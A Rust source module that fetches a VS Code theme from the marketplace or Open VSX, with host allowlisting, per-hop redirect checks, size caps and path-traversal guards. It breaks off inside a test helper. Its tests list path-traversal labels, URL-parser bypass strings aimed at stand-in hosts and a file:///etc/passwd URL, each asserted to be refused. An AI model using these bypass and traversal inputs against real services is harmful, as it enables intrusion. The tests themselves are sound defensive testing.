//! Fetching a VS Code theme from the marketplace (#350).
//!
//! The converter next door reads a theme JSON the user already has. This is
//! the other half the issue asks for: given a marketplace URL or a
//! `publisher.name` id, download the `.vsix`, take the theme JSON out of it,
//! and hand that to the converter.
//!
//! # What this does NOT do
//!
//! **No extension code is fetched to be run, and none is kept.** A `.vsix`
//! is a zip that may contain JavaScript, native binaries and a manifest
//! telling an editor to execute them. croft extracts exactly one member —
//! a theme JSON named by the extension's own `contributes.themes` — into a
//! temporary directory, converts it, and discards the archive. Nothing is
//! installed into an extensions directory, nothing is executed, and no
//! `package.json` field other than the theme list is read.
//!
//! That is the whole trust argument, and it is why this is a narrow path
//! rather than an extension installer: the archive is treated as a hostile
//! container from which one known-shaped file is lifted.

use std::path::{Path, PathBuf};
use std::time::Duration;

use anyhow::{Context, Result, bail};

/// How long the download may take before it is abandoned.
pub const FETCH_TIMEOUT: Duration = Duration::from_secs(60);

/// Largest `.vsix` worth downloading. Theme extensions are tens of
/// kilobytes; sixty-four megabytes means the URL is not what it claimed.
pub const MAX_VSIX_BYTES: u64 = 64 * 1024 * 1024;

/// Largest member this will read into memory as text.
///
/// The shared archive reader's own `MEMBER_CAP` is 100 MB, which is right
/// for a user opening an archive they chose to look at and far too generous
/// for a file downloaded from the internet and parsed as JSON. The two files
/// read here are a `package.json` and a theme — the largest theme on the
/// marketplace is a few hundred kilobytes — so a member past this is not a
/// theme, whatever it claims, and it would otherwise be read into a `String`
/// entire before anything looked at it.
///
/// Smaller than `MAX_VSIX_BYTES` deliberately: a member cap above the cap on
/// the whole archive could never bind, and the point of this one is that it
/// binds well before the archive limit does.
pub const MAX_MEMBER_BYTES: u64 = 8 * 1024 * 1024;

/// Which gallery an extension came from.
///
/// Carried on the id rather than assumed, because the two galleries do not
/// hold the same extensions. The themes bundled with VS Code itself —
/// `vscode.theme-monokai`, `vscode.theme-solarized-light` and their
/// siblings, the ones a user is most likely to reach for — are on Open VSX
/// and answer **404** on the Microsoft gallery. Accepting an `open-vsx.org`
/// URL and then downloading from Microsoft, as this first did, turns those
/// into a download failure whose message names a URL the user never typed.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Gallery {
    /// `marketplace.visualstudio.com`, the Microsoft gallery.
    VisualStudio,
    /// `open-vsx.org`, the Eclipse Foundation's open registry.
    OpenVsx,
}

/// A marketplace extension's identity: `publisher.name` plus the gallery
/// that holds it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ExtensionId {
    pub publisher: String,
    pub name: String,
    pub gallery: Gallery,
}

impl ExtensionId {
    /// The gallery's direct download URL for the latest version, or `None`
    /// for a gallery that needs a version lookup first.
    ///
    /// Note what this does NOT do: it never echoes the input. The URL is
    /// rebuilt from `publisher` and `name`, both of which have passed
    /// `split_id`'s `[A-Za-z0-9_-]` filter, so nothing attacker-shaped can
    /// reach the fetch even if host parsing were looser than it is.
    pub fn vsix_url(&self) -> Option<String> {
        match self.gallery {
            Gallery::VisualStudio => Some(format!(
                "https://marketplace.visualstudio.com/_apis/public/gallery/publishers/{}/vsextensions/{}/latest/vspackage",
                self.publisher, self.name
            )),
            // Open VSX serves each version at its own path, so the download
            // URL is not derivable from the id alone.
            Gallery::OpenVsx => None,
        }
    }

    /// Open VSX's metadata endpoint, which names the download URL.
    pub fn metadata_url(&self) -> String {
        format!(
            "https://open-vsx.org/api/{}/{}/latest",
            self.publisher, self.name
        )
    }
}

/// Parse `publisher.name`, a marketplace item URL, or an
/// `vscode:extension/publisher.name` link into an id.
///
/// Deliberately strict about the host. A URL that merely *looks* like a
/// marketplace link but points elsewhere would otherwise make this a
/// general-purpose downloader pointed at an archive extractor, which is a
/// much larger thing to trust than "fetch a theme from the marketplace".
pub fn parse_ref(input: &str) -> Result<ExtensionId> {
    let raw = input.trim();
    if raw.is_empty() {
        bail!("empty extension reference");
    }
    // `vscode:extension/publisher.name`
    let (candidate, gallery) = if let Some(rest) = raw.strip_prefix("vscode:extension/") {
        (rest.to_string(), Gallery::VisualStudio)
    } else if raw.starts_with("http://") || raw.starts_with("https://") {
        item_name_from_url(raw)?
    } else {
        // A bare id names no gallery; the Microsoft one is the default.
        (raw.to_string(), Gallery::VisualStudio)
    };
    split_id(&candidate, gallery)
}

/// The `publisher.name` a marketplace URL names, and which gallery it is.
fn item_name_from_url(url: &str) -> Result<(String, Gallery)> {
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .unwrap_or(url);
    let (host, tail) = rest.split_once('/').unwrap_or((rest, ""));
    // Host allowlist, exact match: `marketplace.visualstudio.com` and the
    // Open VSX mirror are the two galleries this understands.
    let host = host.split_once('@').map(|(_, h)| h).unwrap_or(host);
    let host = host.split(':').next().unwrap_or(host);
    // Hostnames are case-insensitive, and both galleries are written with
    // capitals in their own docs, so matching the raw bytes would refuse a
    // URL the user pasted from the site itself.
    let host = host.to_ascii_lowercase();
    let gallery = match host.as_str() {
        "marketplace.visualstudio.com" => Gallery::VisualStudio,
        "open-vsx.org" => Gallery::OpenVsx,
        _ => bail!(
            "not a marketplace URL: {host} (expected marketplace.visualstudio.com or open-vsx.org)"
        ),
    };
    if let Some(q) = tail.split_once('?').map(|(_, q)| q) {
        for pair in q.split('&') {
            if let Some(v) = pair.strip_prefix("itemName=") {
                return Ok((v.to_string(), gallery));
            }
        }
    }
    // Open VSX uses a path shape: /extension/publisher/name. Both halves
    // are cut at the same delimiters — an asymmetry here would leave the
    // publisher carrying a `?` that only `split_id` then rejected.
    if let Some(rest) = tail.strip_prefix("extension/")
        && let Some((pubr, name)) = rest.split_once('/')
    {
        let cut = |s: &str| s.split(['/', '?', '#']).next().unwrap_or(s).to_string();
        return Ok((format!("{}.{}", cut(pubr), cut(name)), gallery));
    }
    bail!("marketplace URL carries no itemName= parameter");
}

fn split_id(candidate: &str, gallery: Gallery) -> Result<ExtensionId> {
    let candidate = candidate.split(['?', '#']).next().unwrap_or(candidate);
    let Some((publisher, name)) = candidate.split_once('.') else {
        bail!("expected publisher.name, got {candidate:?}");
    };
    let ok = |s: &str| {
        !s.is_empty()
            && s.chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
    };
    if !ok(publisher) || !ok(name) {
        bail!("expected publisher.name in [A-Za-z0-9_-], got {candidate:?}");
    }
    Ok(ExtensionId {
        publisher: publisher.to_string(),
        name: name.to_string(),
        gallery,
    })
}

/// A scratch directory that removes itself.
///
/// The import has many failure points after the directory exists — the
/// download, the gzip sniff, two member reads, the manifest parse, the theme
/// choice, the include walk — and every early return from any of them used
/// to leave the `.vsix` and everything unpacked from it behind in the temp
/// directory. Ownership belongs to a value whose `Drop` runs on the error
/// path as readily as the success one, rather than to a line at the bottom
/// of a function that an error never reaches.
pub struct Scratch {
    path: PathBuf,
}

impl Scratch {
    /// Create a fresh scratch directory, owner-only where the platform can
    /// express that.
    ///
    /// `create_dir` (not `create_dir_all`) so an existing path is an error
    /// rather than something to adopt or delete, and mode `0o700` so the
    /// inherited umask cannot leave it group- or world-writable: the writes
    /// into it follow symlinks, so a permissive umask would let a local user
    /// plant one between the create and the write.
    pub fn new(path: PathBuf) -> Result<Self> {
        #[cfg(unix)]
        {
            use std::os::unix::fs::DirBuilderExt;
            std::fs::DirBuilder::new()
                .mode(0o700)
                .create(&path)
                .with_context(|| format!("making {}", path.display()))?;
        }
        #[cfg(not(unix))]
        std::fs::create_dir(&path).with_context(|| format!("making {}", path.display()))?;
        Ok(Self { path })
    }

    /// The directory itself.
    pub fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        // Nothing useful to do with a failure here, and it must not mask the
        // error that is usually already on its way out.
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

/// A theme label reduced to a safe file stem.
///
/// The label is free-form text from inside the archive — the one field on
/// `ContributedTheme` that no charset rule has touched, unlike the publisher
/// and name, which `split_id` restricts. Building a path out of one is a
/// write-anywhere primitive: `"../../x"` climbs out of the scratch directory,
/// and `Path::join` with an ABSOLUTE label discards the base entirely, so the
/// write lands exactly where the label says.
///
/// No caller here needs it any more: `extract_theme_chain` writes every
/// member at its own archive-relative path, so the label never reaches the
/// filesystem at all and the hazard is gone by construction rather than by
/// sanitising. It stays, with its tests, because the property is the kind
/// that gets rediscovered the hard way — the next caller to name a file after
/// a theme should find this instead of writing it again.
///
/// Same class as `split_id`'s: keep `[A-Za-z0-9_-]`, and let everything else
/// become a separator.
#[allow(dead_code)]
pub fn file_stem(label: &str) -> String {
    let mapped: String = label
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
                c
            } else {
                '-'
            }
        })
        .collect();
    let trimmed = mapped.trim_matches('-');
    if trimmed.is_empty() {
        return String::from("theme");
    }
    // Nothing bounds a label's length, and the stem becomes a real filename:
    // past ~255 bytes the write fails with ENAMETOOLONG. That fails closed
    // rather than dangerously, but it fails on the theme's NAME, which is a
    // baffling place for an import to stop. 64 is far more than any real
    // theme name needs. Trimmed again because the cut can land on a `-`.
    let capped: String = trimmed.chars().take(64).collect();
    let capped = capped.trim_matches('-');
    // The cut can leave nothing but separators behind, which would put the
    // empty name back that the guard above just ruled out.
    if capped.is_empty() {
        String::from("theme")
    } else {
        capped.to_string()
    }
}

/// Resolve VS Code's `%key%` localisation placeholders against an NLS
/// bundle.
///
/// Manifests may write a label as `%themeLabel%` and keep the real text in
/// `package.nls.json`; VS Code substitutes it before displaying anything.
/// Without this, the themes VS Code itself bundles import under the literal
/// label `%themeLabel%` and derive an id of `themelabel` — which is not a
/// theme name any user typed or would recognise.
///
/// An unresolvable key is left exactly as it is rather than blanked: showing
/// `%themeLabel%` is confusing, but showing nothing is worse.
fn resolve_nls(value: &str, nls: Option<&serde_json::Value>) -> String {
    let Some(key) = value.strip_prefix('%').and_then(|v| v.strip_suffix('%')) else {
        return value.to_string();
    };
    nls.and_then(|n| n.get(key))
        .and_then(|v| v.as_str())
        .unwrap_or(value)
        .to_string()
}

/// One theme a `.vsix` contributes, as its `package.json` declares it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ContributedTheme {
    /// The label a user would recognise ("One Dark Pro").
    pub label: String,
    /// Archive-relative path to the theme JSON.
    pub path: String,
}

/// The themes a `package.json` contributes, in declaration order.
///
/// Only `contributes.themes` is read. Every other field — `main`,
/// `activationEvents`, `scripts` — is ignored by construction, because the
/// archive is never installed and nothing in it is executed.
pub fn contributed_themes(
    package_json: &str,
    nls_json: Option<&str>,
) -> Result<Vec<ContributedTheme>> {
    let v: serde_json::Value =
        serde_json::from_str(package_json).context("package.json is not valid JSON")?;
    let Some(list) = v.pointer("/contributes/themes").and_then(|t| t.as_array()) else {
        bail!("this extension contributes no themes");
    };
    // A malformed bundle is not worth failing the import over: the labels
    // simply stay unresolved, which is what happens without one anyway.
    let nls: Option<serde_json::Value> = nls_json.and_then(|text| serde_json::from_str(text).ok());
    let mut out = Vec::new();
    for t in list {
        let Some(path) = t.get("path").and_then(|p| p.as_str()) else {
            continue;
        };
        let label = t
            .get("label")
            .and_then(|l| l.as_str())
            .or_else(|| t.get("id").and_then(|l| l.as_str()))
            .unwrap_or(path);
        out.push(ContributedTheme {
            // `./themes/x.json` is how most manifests spell it; the archive
            // member has no leading `./`.
            path: path.trim_start_matches("./").to_string(),
            label: resolve_nls(label, nls.as_ref()),
        });
    }
    if out.is_empty() {
        bail!("this extension contributes no themes");
    }
    Ok(out)
}

/// Pick the theme to convert: the one whose label matches `wanted`
/// case-insensitively, or the only one, or an error listing the choices.
///
/// An extension contributing several themes (Catppuccin ships four) must
/// not silently convert whichever happens to be first — the user would get
/// a theme they did not ask for and no indication why.
pub fn pick_theme<'a>(
    themes: &'a [ContributedTheme],
    wanted: Option<&str>,
) -> Result<&'a ContributedTheme> {
    if let Some(w) = wanted {
        return themes
            .iter()
            .find(|t| t.label.eq_ignore_ascii_case(w))
            .with_context(|| {
                let names: Vec<&str> = themes.iter().map(|t| t.label.as_str()).collect();
                format!(
                    "no theme called {w:?}; this extension has: {}",
                    names.join(", ")
                )
            });
    }
    match themes {
        [only] => Ok(only),
        many => {
            let names: Vec<&str> = many.iter().map(|t| t.label.as_str()).collect();
            bail!(
                "this extension contributes {} themes; pass --theme with one of: {}",
                many.len(),
                names.join(", ")
            )
        }
    }
}

/// Download the `.vsix` for `id` into `dir`, returning the file's path.
pub fn download_vsix(id: &ExtensionId, dir: &Path) -> Result<PathBuf> {
    let url = match id.vsix_url() {
        Some(url) => url,
        None => resolve_open_vsx_download(id)?,
    };
    let resp = get_checked(&url).with_context(|| format!("downloading {url}"))?;
    let dest = dir.join(format!("{}.{}.vsix", id.publisher, id.name));
    let bytes =
        crate::net::read_capped(resp.into_body().into_reader(), MAX_VSIX_BYTES).map_err(|e| {
            if crate::net::too_large(&e) {
                anyhow::anyhow!(
                    "refusing a .vsix larger than {} bytes — that is not a theme",
                    MAX_VSIX_BYTES
                )
            } else {
                anyhow::Error::new(e).context("reading the .vsix body")
            }
        })?;
    let bytes = gunzip_if_needed(bytes)?;
    std::fs::write(&dest, &bytes).with_context(|| format!("writing {}", dest.display()))?;
    Ok(dest)
}

/// Hosts this module will fetch from.
///
/// The download hosts are NOT the same set as the two galleries a reference
/// may name: Open VSX answers its download URL with a 302 to its CDN
/// (`openvsx.eclipsecontent.org`), so refusing every redirect refuses every
/// Open VSX theme. Following redirects blindly is the other error — ureq
/// re-applies no host policy across a hop, so one open redirect at a gallery
/// would carry the fetch anywhere. Hence: follow hops by hand, and check each
/// one against this list.
const FETCH_HOSTS: [&str; 4] = [
    "marketplace.visualstudio.com",
    // The Microsoft gallery's own asset host, should it ever start using it.
    "gallery.vsassets.io",
    "open-vsx.org",
    // Open VSX's CDN, which its download URLs redirect to.
    "openvsx.eclipsecontent.org",
];

/// The host of an `https://` URL, lowercased, parsed with the `url` crate so
/// `?`, `#`, `\` and userinfo cannot create a parser differential with the
/// HTTP client.
#[cfg(test)]
fn host_of(raw: &str) -> Option<String> {
    let parsed = url::Url::parse(raw).ok()?;
    if parsed.scheme() != "https" {
        return None;
    }
    let host = parsed.host_str()?;
    (!host.is_empty()).then(|| host.to_ascii_lowercase())
}

/// Parse and validate a marketplace URL against the host allowlist, requiring
/// `https`, rejecting any userinfo or non-default port, and returning the
/// canonical parsed `Url` so `ureq` dials the exact authority we verified.
fn parse_checked_url(raw: &str) -> Result<url::Url> {
    let parsed = url::Url::parse(raw).map_err(|_| anyhow::anyhow!("not an https URL: {raw}"))?;
    if parsed.scheme() != "https" {
        bail!("not an https URL: {raw}");
    }
    if !parsed.username().is_empty() || parsed.password().is_some() {
        bail!("refusing marketplace URL with userinfo: {raw}");
    }
    if let Some(port) = parsed.port()
        && port != 443
    {
        bail!("refusing marketplace URL on non-standard port {port}: {raw}");
    }
    let Some(host) = parsed.host_str().map(str::to_ascii_lowercase) else {
        bail!("not an https URL: {raw}");
    };
    if !FETCH_HOSTS.contains(&host.as_str()) {
        bail!("refusing to fetch from {host} — not a marketplace host");
    }
    Ok(parsed)
}

/// Refuse a URL that is not on an allowed host, naming the host so the
/// failure is legible rather than a bare connection error.
#[cfg(test)]
fn check_host(url: &str) -> Result<()> {
    parse_checked_url(url).map(|_| ())
}

/// How many `include` hops a theme may take inside the archive.
///
/// Matches the converter's own `MAX_INCLUDE_DEPTH`: this walk exists to put
/// the files where the converter will look for them, so refusing a chain it
/// would accept — or accepting one it would refuse — is the wrong shape.
const MAX_CHAIN: usize = 8;

/// Extract the chosen theme AND every file its `include` chain names
/// (plus any `tokenColors` file each theme names), keeping each at its own archive-relative path. Returns the path of the
/// theme itself.
///
/// The naive version wrote the one member out under a flat name at the
/// scratch root, which silently broke every theme that extends another. That
/// is not a rare shape: of the eight themes VS Code itself ships, four use
/// `include`, and `dark_modern` → `dark_plus` → `dark_vs` is two hops deep.
/// The converter resolves an include RELATIVE TO THE INCLUDING FILE, so the
/// layout is load-bearing and flattening it destroys exactly the information
/// the resolution needs.
///
/// Traversal is refused here as well as in the converter. The converter's
/// check is what protects a theme the user already has; this one protects
/// the extraction itself, which runs first and writes files.
pub fn extract_theme_chain(vsix: &Path, theme_path: &str, scratch: &Path) -> Result<PathBuf> {
    let mut pending = vec![theme_path.trim_start_matches("./").to_string()];
    let mut seen: Vec<String> = Vec::new();
    let mut entry: Option<PathBuf> = None;
    while let Some(rel) = pending.pop() {
        // A cycle would otherwise spin until the depth cap; naming it is a
        // better error than "chain too deep".
        if seen.contains(&rel) {
            continue;
        }
        if seen.len() >= MAX_CHAIN {
            bail!("include chain longer than {MAX_CHAIN} files (a cycle?)");
        }
        let (text, dest) = extract_member_at(vsix, &rel, scratch)?;
        if entry.is_none() {
            entry = Some(dest);
        }
        seen.push(rel.clone());
        let (include, token_colors) = referenced_files(&text);
        // A string `tokenColors` names a file the converter reads beside the
        // theme (#1177), so it has to arrive too. It is a leaf: its own
        // contents name no further files.
        if let Some(file) = token_colors {
            extract_member_at(vsix, &sibling_of(&rel, &file), scratch)?;
        }
        if let Some(inc) = include {
            pending.push(sibling_of(&rel, &inc));
        }
    }
    entry.ok_or_else(|| anyhow::anyhow!("no theme file extracted"))
}

/// Extract the archive member at `rel` (relative to `extension/`) to the
/// same relative path under `scratch`, returning its text and where it went.
fn extract_member_at(vsix: &Path, rel: &str, scratch: &Path) -> Result<(String, PathBuf)> {
    let text = read_member(vsix, &format!("extension/{rel}"), scratch)
        .with_context(|| format!("reading the theme member {rel}"))?;
    let dest = contained_scratch_path(scratch, rel)?;
    if let Some(parent) = dest.parent() {
        std::fs::create_dir_all(parent).with_context(|| format!("making {}", parent.display()))?;
    }
    std::fs::write(&dest, &text).with_context(|| format!("writing {}", dest.display()))?;
    Ok((text, dest))
}

/// `name`, as the theme at `rel` names it, resolved against that theme's
/// directory, exactly as the converter will resolve it.
fn sibling_of(rel: &str, name: &str) -> String {
    let base = Path::new(rel).parent().unwrap_or(Path::new(""));
    let joined = base.join(name.trim_start_matches("./"));
    joined.to_string_lossy().replace('\\', "/")
}

/// The `include` field of a theme document and its `tokenColors` field when
/// that is a file path rather than an inline array.
///
/// Comments and trailing commas are stripped first, through the same
/// `strip_jsonc` the converter uses: a theme carrying them is ordinary, and a
/// stricter parse here would skip files the converter then goes on to read
/// successfully.
fn referenced_files(text: &str) -> (Option<String>, Option<String>) {
    let stripped = crate::jsonc::strip_jsonc(text);
    let Ok(v) = serde_json::from_str::<serde_json::Value>(&stripped) else {
        return (None, None);
    };
    let field = |k: &str| v.get(k).and_then(|x| x.as_str()).map(str::to_string);
    (field("include"), field("tokenColors"))
}

/// Join `rel` under `scratch`, refusing anything that would land outside it.
///
/// The path comes from inside the archive, so it gets the same treatment as
/// any other attacker-supplied path: no absolute paths, no `..`, no escaping
/// the directory this import owns.
fn contained_scratch_path(scratch: &Path, rel: &str) -> Result<PathBuf> {
    let candidate = Path::new(rel);
    if candidate.is_absolute() {
        bail!("theme path {rel} is absolute");
    }
    let mut out = scratch.to_path_buf();
    for comp in candidate.components() {
        match comp {
            std::path::Component::Normal(c) => out.push(c),
            std::path::Component::CurDir => {}
            _ => bail!("theme path {rel} escapes the import directory"),
        }
    }
    if !out.starts_with(scratch) {
        bail!("theme path {rel} escapes the import directory");
    }
    Ok(out)
}

/// The agent every request here goes through: one timeout, and redirects
/// handled by the caller rather than by ureq.
fn agent(url: &str) -> ureq::Agent {
    crate::net::builder(url)
        .timeout(FETCH_TIMEOUT)
        .redirects(0)
        .build()
}

/// How many hops a fetch may take before it is treated as a loop.
const MAX_HOPS: usize = 4;

/// GET `url`, following redirects ONE AT A TIME and re-checking the host at
/// every hop.
///
/// This is the module's trust boundary in its load-bearing form. The
/// allowlist on user input decides where a fetch may START; without this it
/// would say nothing about where the bytes finally come from, and a single
/// open redirect at either gallery would make the check decorative.
fn get_checked(url: &str) -> Result<ureq::http::Response<ureq::Body>> {
    let mut current = parse_checked_url(url)?;
    for _ in 0..MAX_HOPS {
        let canonical = current.as_str().to_string();
        let resp = agent(&canonical)
            .get(&canonical)
            .call()
            .with_context(|| format!("fetching {canonical}"))?;
        let status = resp.status().as_u16();
        if !(300..400).contains(&status) {
            return Ok(resp);
        }
        let Some(next) = resp.headers().get("location").and_then(|v| v.to_str().ok()) else {
            bail!("{canonical} answered {status} with no location");
        };
        let resolved = current
            .join(next)
            .with_context(|| format!("cannot resolve {next} against {canonical}"))?;
        current = parse_checked_url(resolved.as_str())?;
    }
    bail!("too many redirects fetching {current}")
}

/// Ask Open VSX where the latest `.vsix` lives.
///
/// Open VSX serves each version at its own path, so unlike the Microsoft
/// gallery there is no "latest" download URL to build from the id alone.
/// The answer names a URL, which means a URL from the network reaches the
/// fetch — so it is checked against the SAME host allowlist as user input
/// before it is used. A registry that started answering with a link
/// elsewhere would otherwise walk the download straight off the boundary
/// `parse_ref` exists to draw.
fn resolve_open_vsx_download(id: &ExtensionId) -> Result<String> {
    let meta_url = id.metadata_url();
    let resp = get_checked(&meta_url).with_context(|| format!("looking up {meta_url}"))?;
    let body = crate::net::read_capped(resp.into_body().into_reader(), MAX_MEMBER_BYTES)
        .map_err(anyhow::Error::new)
        .and_then(|bytes| String::from_utf8(bytes).map_err(anyhow::Error::new))
        .context("reading the Open VSX metadata")?;
    let doc: serde_json::Value =
        serde_json::from_str(&body).context("parsing the Open VSX metadata")?;
    let Some(url) = doc
        .get("files")
        .and_then(|f| f.get("download"))
        .and_then(|d| d.as_str())
    else {
        bail!(
            "Open VSX names no download for {}.{}",
            id.publisher,
            id.name
        );
    };
    // The URL came off the network, so it gets the same check as user input.
    let canonical =
        parse_checked_url(url).with_context(|| format!("Open VSX named a download at {url}"))?;
    Ok(canonical.into())
}

/// The gallery serves the `.vsix` gzipped, and answers with the compressed
/// bytes unless the client negotiates otherwise — so what arrives is a
/// gzip stream wrapping a zip, and handing it straight to the zip reader
/// fails with "Could not find EOCD". Sniff the magic rather than trusting
/// a header: this is the one place the archive's shape is knowable for
/// certain, and a mislabelled response should still work.
fn gunzip_if_needed(bytes: Vec<u8>) -> Result<Vec<u8>> {
    use std::io::Read;
    if !bytes.starts_with(&[0x1f, 0x8b]) {
        return Ok(bytes);
    }
    let mut out = Vec::new();
    flate2::read::GzDecoder::new(&bytes[..])
        .take(MAX_VSIX_BYTES + 1)
        .read_to_end(&mut out)
        .context("decompressing the gzipped .vsix")?;
    if out.len() as u64 > MAX_VSIX_BYTES {
        bail!(
            "refusing a .vsix that decompresses past {} bytes",
            MAX_VSIX_BYTES
        );
    }
    Ok(out)
}

/// Read one member of the `.vsix` as text, through the shared archive
/// reader so the traversal guard and the size cap apply.
pub fn read_member(vsix: &Path, member: &str, scratch: &Path) -> Result<String> {
    let extracted =
        crate::archive::extract_member(vsix, crate::archive::ArchiveKind::Zip, member, scratch)
            .with_context(|| format!("extracting {member}"))?;
    // Check the size on disk BEFORE reading: `read_to_string` on a member
    // the shared cap allowed (100 MB) would allocate all of it first.
    let len = std::fs::metadata(&extracted)
        .with_context(|| format!("sizing {member}"))?
        .len();
    if len > MAX_MEMBER_BYTES {
        bail!("{member} is {len} bytes — that is not a theme file");
    }
    std::fs::read_to_string(&extracted).with_context(|| format!("reading {member}"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_reference_shape_resolves_to_the_same_id() {
        let ms = ExtensionId {
            publisher: "zhuangtongfa".into(),
            name: "material-theme".into(),
            gallery: Gallery::VisualStudio,
        };
        for input in [
            "zhuangtongfa.material-theme",
            "vscode:extension/zhuangtongfa.material-theme",
            "https://marketplace.visualstudio.com/items?itemName=zhuangtongfa.material-theme",
            "https://marketplace.visualstudio.com/items?ssr=false&itemName=zhuangtongfa.material-theme",
            "  zhuangtongfa.material-theme  ",
            // Hostnames are case-insensitive; the site itself writes capitals.
            "https://Marketplace.VisualStudio.com/items?itemName=zhuangtongfa.material-theme",
        ] {
            assert_eq!(parse_ref(input).unwrap(), ms, "for {input}");
        }
        assert_eq!(
            ms.vsix_url().unwrap(),
            "https://marketplace.visualstudio.com/_apis/public/gallery/publishers/zhuangtongfa/vsextensions/material-theme/latest/vspackage"
        );
    }

    /// An Open VSX reference must not be downloaded from Microsoft.
    ///
    /// The two galleries hold different extensions — the themes bundled with
    /// VS Code are on Open VSX and 404 on the Microsoft gallery — so routing
    /// one to the other is a download failure naming a URL the user never
    /// typed. This is a regression pin: the id alone used to be the whole
    /// answer, which made the two references indistinguishable.
    #[test]
    fn an_open_vsx_reference_keeps_its_gallery() {
        let id = parse_ref("https://open-vsx.org/extension/vscode/theme-monokai").unwrap();
        assert_eq!(id.publisher, "vscode");
        assert_eq!(id.name, "theme-monokai");
        assert_eq!(id.gallery, Gallery::OpenVsx);
        // No derivable download URL, so nothing can point at the wrong host.
        assert!(id.vsix_url().is_none());
        assert!(id.metadata_url().starts_with("https://open-vsx.org/api/"));

        // The same id from the Microsoft gallery keeps ITS gallery.
        let ms = parse_ref("vscode.theme-monokai").unwrap();
        assert_eq!(ms.gallery, Gallery::VisualStudio);
        assert!(
            ms.vsix_url()
                .unwrap()
                .contains("marketplace.visualstudio.com")
        );
        assert_ne!(id, ms);
    }

    /// The theme LABEL is free text from inside a hostile archive, and it
    /// used to name the file the theme was written to. `Path::join` with an
    /// absolute label discards the base entirely, so the write landed
    /// exactly where the label said — walking straight past the archive
    /// guard that had just done its job correctly.
    #[test]
    fn a_hostile_theme_label_cannot_name_a_path() {
        let scratch = Path::new("/tmp/croft-scratch-fixture");
        for label in [
            "../../../../tmp/PWNED",
            "/etc/cron.d/pwn",
            "..",
            "../..",
            "a/b/c",
            "a\\b",
            "....//....//x",
        ] {
            let stem = file_stem(label);
            assert!(
                !stem.contains('/') && !stem.contains('\\'),
                "{label:?} kept a separator: {stem:?}"
            );
            assert!(stem != ".." && stem != ".", "{label:?} stayed traversal");
            let out = scratch.join(format!("{stem}.json"));
            assert!(
                out.starts_with(scratch),
                "{label:?} escaped the scratch dir: {}",
                out.display()
            );
        }
        // A label with nothing to keep still yields a usable name.
        assert_eq!(file_stem("///"), "theme");
        assert_eq!(file_stem(""), "theme");

        // Nothing bounds a label's length, and the stem becomes a filename:
        // past ~255 bytes the write fails with ENAMETOOLONG, stopping the
        // import on the theme's NAME. Every stem stays a usable filename.
        for label in [
            "x".repeat(4096),
            format!("{}{}", "a".repeat(70), "/".repeat(70)),
            // A cut landing in a run of separators must not empty the stem.
            format!("{}{}", "-".repeat(64), "real"),
            "é".repeat(300),
        ] {
            let stem = file_stem(&label);
            assert!(
                !stem.is_empty(),
                "empty stem for a {}-char label",
                label.len()
            );
            assert!(stem.len() <= 64, "stem of {} bytes: {stem:?}", stem.len());
            assert!(!stem.starts_with('-') && !stem.ends_with('-'), "{stem:?}");
        }
        // And an ordinary label survives recognisably, so a marketplace
        // import and a file import of the same theme still agree on an id.
        assert_eq!(file_stem("Nord"), "Nord");
        assert_eq!(file_stem("One Dark Pro"), "One-Dark-Pro");
    }

    /// Every hop is checked, not just the first.
    ///
    /// The allowlist on user input decides where a fetch may START. Open VSX
    /// answers its download URL with a 302 to its CDN, so hops must be
    /// followed — and the moment they are, a single open redirect at either
    /// gallery would carry the fetch anywhere unless each hop is re-checked.
    #[test]
    fn only_marketplace_hosts_are_fetched_from() {
        for url in [
            "https://marketplace.visualstudio.com/_apis/x",
            "https://open-vsx.org/api/vscode/theme-monokai/latest",
            "https://openvsx.eclipsecontent.org/vscode/theme-monokai/1.0.0/x.vsix",
            // Case is not significant in a hostname.
            "https://Open-VSX.org/api/a/b/latest",
        ] {
            assert!(check_host(url).is_ok(), "must allow {url}");
        }
        for url in [
            "https://evil.test/x.vsix",
            // The shapes that defeat a naive prefix or suffix check.
            "https://open-vsx.org.evil.test/x.vsix",
            "https://evil.test/open-vsx.org/x.vsix",
            "https://open-vsx.org@evil.test/x.vsix",
            "https://openvsx.eclipsecontent.org.evil.test/x",
            // Parser-differential bypasses: `?`, `#`, `\` terminate authority.
            "https://evil.example?@open-vsx.org/x.vsix",
            "https://evil.example#@open-vsx.org/x.vsix",
            "https://evil.example\\@open-vsx.org/x.vsix",
            "https://evil.example:443?@open-vsx.org/x.vsix",
            // Userinfo and non-default ports are rejected outright.
            "https://evil.test@open-vsx.org/x.vsix",
            "https://user:pass@open-vsx.org/x.vsix",
            "https://open-vsx.org:8443/x.vsix",
            // Not https at all.
            "http://open-vsx.org/x.vsix",
            "file:///etc/passwd",
            "",
        ] {
            assert!(check_host(url).is_err(), "must refuse {url}");
        }
        // RFC 3986 / WHATWG authority extraction agrees with the HTTP client.
        assert_eq!(
            host_of("https://evil.test@open-vsx.org/x").as_deref(),
            Some("open-vsx.org")
        );
        assert_eq!(
            host_of("https://evil.example?@open-vsx.org/x.vsix").as_deref(),
            Some("evil.example")
        );
        assert_eq!(
            host_of("https://evil.example#@open-vsx.org/x.vsix").as_deref(),
            Some("evil.example")
        );
        assert_eq!(
            host_of("https://evil.example\\@open-vsx.org/x.vsix").as_deref(),
            Some("evil.example")
        );
        // Protocol-relative or userinfo-shaped redirect Locations cannot escape.
        let base = parse_checked_url("https://open-vsx.org/api/a/b/latest").unwrap();
        for bad_loc in [
            "//evil.example/x.vsix",
            "https://evil.example?@open-vsx.org/x.vsix",
            "http://open-vsx.org/x.vsix",
        ] {
            let joined = base.join(bad_loc).unwrap();
            assert!(
                parse_checked_url(joined.as_str()).is_err(),
                "redirect {bad_loc} must be refused"
            );
        }
    }

    /// Build a `.vsix` holding the given `(member, contents)` pairs.
    fn make_vsix(path: &Path, members: &[(&str, &str)]) {
        use std::io::Write as _;
        let f = std::fs::File::create(path).unwrap();
        let mut z = zip::ZipWriter::new(f);
        let opts = zip::write::SimpleFileOptions::default()
